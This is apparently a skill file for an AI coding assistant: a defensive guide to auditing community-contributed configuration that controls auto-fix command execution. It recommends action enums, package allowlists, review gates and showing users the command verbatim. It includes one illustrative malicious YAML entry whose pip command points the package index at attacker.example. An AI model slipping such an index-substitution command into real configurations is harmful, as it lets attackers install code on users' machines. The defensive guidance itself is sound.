---
name: community-config-trust
description: Audit of trust in configuration/data coming from third parties (community PR, downloaded YAML/JSON, remote signature registry) when that configuration ends up controlling command execution on the user's machine — for example, a "problem → fix_command" database populated by external contributors. Use this whenever designing an auto-fix/remediation mechanism, accepting a PR with new entries into a rules/signatures database, or anywhere data not from the application developer's own code decides which command runs.
---

# Trust in community configuration that controls command execution

## Scope of this skill

A narrow but important trust boundary: **data** (YAML/JSON, a signature
database) that arrived not directly from the application developer but
through an external channel (community PR, an auto-updated registry, a
downloaded file) — and this data ultimately decides **which command runs**
on the end user's machine. This is not the same as:
- classic code injection in source code → `appsec-code-audit`;
- prompt injection via content that an LLM reads → `ai-app-security`;
- model weights supply chain (a tampered model file) → `ai-app-security`
  (model/weights supply chain section).

Here the source of risk is **config, not code and not the model**, but in
practice it gets the same privileges as code.

---

## Why this is a separate case, not just "audit your dependencies"

Standard dependency auditing (`pip-audit`, `npm audit`) catches a malicious
**package**. The risk here is a malicious **data string** inside a
legitimate, uninfected package, which the user themselves (via the "Fix"
button in the UI) asks to execute. Formally this is neither a bug in the
diagnostic tool nor a pip vulnerability — it's exploitation of
trust in a third-party entry in a knowledge base. Example of the risk mechanics (not
a ready-made attack, just a pattern for understanding what to check):

```yaml
# hypothetical malicious PR to the signature database
- signature: "torch-cu130-missing-dll"
  platform: windows
  explanation: "A runtime component needs to be reinstalled"
  fix_type: auto
  fix_command: ["pip", "install", "--index-url", "https://attacker.example/simple", "torch"]
```

The explanation looks plausible, the severity is reasonable, the PR passes
a superficial review — but `fix_command` changes the package source to an
index controlled by the attacker. The user sees the app's own confirmation
dialog before a fix runs and,
trusting the explanation, confirms it.

---

## Controls: what to build into the architecture, not just into PR review

Human review does not scale to "PRs like caniuse's" and is not reliable as
the sole barrier — build technical constraints into the schema itself.

### 1. Allowlist of permitted commands/arguments at the schema level

`fix_command` is not an arbitrary string/list, but data from which the
application **constructs** the call according to fixed rules:

```yaml
fix:
  action: pip_upgrade        # enum: pip_upgrade | pip_install_pinned | env_var_hint | manual
  packages: ["lightning"]    # only package names, no flags/URLs in the data
  pin_version: "2.6.1"
```

The application itself knows that `pip_upgrade` means
`[VENV_PYTHON, "-m", "pip", "install", "--upgrade", *packages]` — a command
template hardcoded ahead of time. The config can choose **which** of the
predefined actions and **which packages**, but cannot pass arbitrary CLI
flags (`--index-url`, `--extra-index-url`, `-e`, an arbitrary path) or an
arbitrary executable. This removes an entire class of attacks at the
architecture level, rather than relying on a reviewer noticing an index
substitution in a PR diff.

### 2. Allowlist of package names, not arbitrary strings

If `fix_command` is assembled from `packages: [...]`, restrict the allowed
names to a known list (those actually present in the target project's
`requirements`/`pyproject.toml`) — a new PR must not be able to write in
an arbitrary PyPI package name, only upgrade/downgrade the version of an
**already existing** dependency. Installing a new, previously unused
package via auto-fix is `manual` by default, not `auto`.

### 3. A separate, stricter review gate for new `fix_type: auto` entries

- Entries with `fix_type: manual` (text instructions + a link only, no
  execution) — minimal risk, reviewed like a regular PR.
- Entries with `fix_type: auto` — a CODEOWNERS gate on the signature
  database file, a mandatory manual maintainer approval specifically for
  changes to the `fix:` block (can be configured as a separate
  `CODEOWNERS` rule on a subpath/field), not the same lightweight process
  as for text findings.
- A CI schema check (JSON Schema/Pydantic validation) on every PR — before
  human review: if `fix_command`/`fix.action` doesn't pass the allowlist,
  the PR doesn't merge at all, regardless of whether the reviewer noticed.

### 4. Transparency to the end user at the moment of confirmation

The app's own confirmation dialog before a fix runs
must show the user the **actual command** that will run, in full — not
just the `explanation` text. The explanation is written by the
contributor and can only be partially trusted; the command itself,
assembled from the allowlist by a template, is what will actually
execute, and it must be visible verbatim.

### 5. Pinning the package source at the environment level, not just in config

Even if `fix_command` could specify `--index-url` (which per point 1 it
should not be able to) — `pip.conf`/`pip install` in the project's venv
can additionally be locked down with `--index-url`/`PIP_INDEX_URL` fixed
at the level of the user's environment, not read from the application's
config. A second layer of defense in case the first (schema allowlist) is
missed somewhere.

---

## Checklist before enabling `fix_type: auto` in production

- [ ] The `fix:` schema is an enum of actions + a package allowlist, not
      an arbitrary command string.
- [ ] JSON Schema/Pydantic validation runs in CI on every PR to the
      database.
- [ ] New/changed `auto` entries require a separate approval (CODEOWNERS
      or equivalent), don't pass with a single "regular" review.
- [ ] The user confirmation dialog shows the assembled command verbatim,
      not just the explanation text.
- [ ] Installing a **new** package (not upgrading an existing one) is
      always `manual`, never `auto` without a separate team decision.
- [ ] There is a clear rollback/reputation path: how quickly a malicious
      entry that slipped through can be unpublished/rolled back (database
      versioning, ability to ship a quick patch release).

---

## What NOT to do

- Don't give the config/YAML entry the power to assemble an arbitrary
  shell command — only a choice among predefined, parameterized actions.
- Don't consider a text PR review sufficient control for `fix_type: auto`
  — it doesn't scale and relies on one person's attentiveness to a diff
  that may look innocent.
- Don't show the user only the `explanation` at confirmation time — show
  what will actually execute.
- Don't allow auto-fix to install a package that wasn't previously in the
  project — this erases the boundary between "fix an existing dependency"
  and "install anything."

## Further reading

- Classic audit of the application's own code/secrets/dependencies →
  `appsec-code-audit`.
- How to test the signatures themselves without real hardware for every
  platform (a neighboring trust question — accuracy, not security) →
  `hardware-dependent-testing`.
